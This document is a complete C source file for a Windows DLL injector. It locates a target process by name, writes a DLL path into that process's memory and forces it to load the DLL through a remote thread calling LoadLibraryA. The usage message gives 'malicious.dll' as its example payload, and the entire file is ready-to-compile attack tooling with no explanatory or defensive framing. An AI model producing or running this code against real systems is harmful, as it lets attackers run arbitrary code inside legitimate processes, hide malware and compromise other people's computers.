#include <windows.h>
#include <stdio.h>
#include <TlHelp32.h>

// Function to get process ID by name
DWORD GetProcessIdByName(const char* processName) {
    DWORD processId = 0;
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (hSnapshot != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32 processEntry;
        processEntry.dwSize = sizeof(PROCESSENTRY32);

        if (Process32First(hSnapshot, &processEntry)) {
            do {
                if (_stricmp(processEntry.szExeFile, processName) == 0) {
                    processId = processEntry.th32ProcessID;
                    break;
                }
            } while (Process32Next(hSnapshot, &processEntry));
        }
        CloseHandle(hSnapshot);
    }
    return processId;
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: injector.exe <process_name> <dll_path>\n");
        printf("Example: injector.exe notepad.exe C:\\path\\to\\malicious.dll\n");
        return 1;
    }

    const char* processName = argv[1];
    const char* dllPath = argv[2];

    // Get the process ID for the target process
    DWORD processId = GetProcessIdByName(processName);
    if (processId == 0) {
        printf("Process '%s' not found. Make sure it's running.\n", processName);
        return 1;
    }

    printf("Target process '%s' found with PID: %d\n", processName, processId);

    // 1. Open the target process with appropriate access rights
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (hProcess == NULL) {
        printf("Failed to open process. Error code: %d\n", GetLastError());
        return 1;
    }

    // 2. Allocate memory in the target process for the DLL path
    size_t dllPathSize = strlen(dllPath) + 1;
    LPVOID remoteDllPath = VirtualAllocEx(hProcess, NULL, dllPathSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (remoteDllPath == NULL) {
        printf("Failed to allocate memory in target process. Error code: %d\n", GetLastError());
        CloseHandle(hProcess);
        return 1;
    }

    // 3. Write the DLL path to the allocated memory
    if (!WriteProcessMemory(hProcess, remoteDllPath, dllPath, dllPathSize, NULL)) {
        printf("Failed to write to process memory. Error code: %d\n", GetLastError());
        VirtualFreeEx(hProcess, remoteDllPath, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    // 4. Get the address of LoadLibraryA function (explicitly using ANSI version)
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (hKernel32 == NULL) {
        printf("Failed to get kernel32.dll module handle. Error code: %d\n", GetLastError());
        VirtualFreeEx(hProcess, remoteDllPath, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    FARPROC pLoadLibraryA = GetProcAddress(hKernel32, "LoadLibraryA");
    if (pLoadLibraryA == NULL) {
        printf("Failed to get LoadLibraryA address. Error code: %d\n", GetLastError());
        VirtualFreeEx(hProcess, remoteDllPath, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    // 5. Create a remote thread in the target process that calls LoadLibraryA with the DLL path
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)pLoadLibraryA,
        remoteDllPath, 0, NULL);
    if (hThread == NULL) {
        printf("Failed to create remote thread. Error code: %d\n", GetLastError());
        VirtualFreeEx(hProcess, remoteDllPath, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    printf("DLL injection initiated. Thread ID: %d\n", GetThreadId(hThread));

    // Wait for the thread to finish execution
    WaitForSingleObject(hThread, INFINITE);

    // Get the thread exit code (which should be the base address of the loaded DLL)
    DWORD exitCode = 0;
    GetExitCodeThread(hThread, &exitCode);
    printf("DLL Base Address: 0x%08X\n", exitCode);

    // Clean up resources
    CloseHandle(hThread);
    VirtualFreeEx(hProcess, remoteDllPath, 0, MEM_RELEASE);
    CloseHandle(hProcess);

    printf("DLL injection completed successfully!\n");
    return 0;
}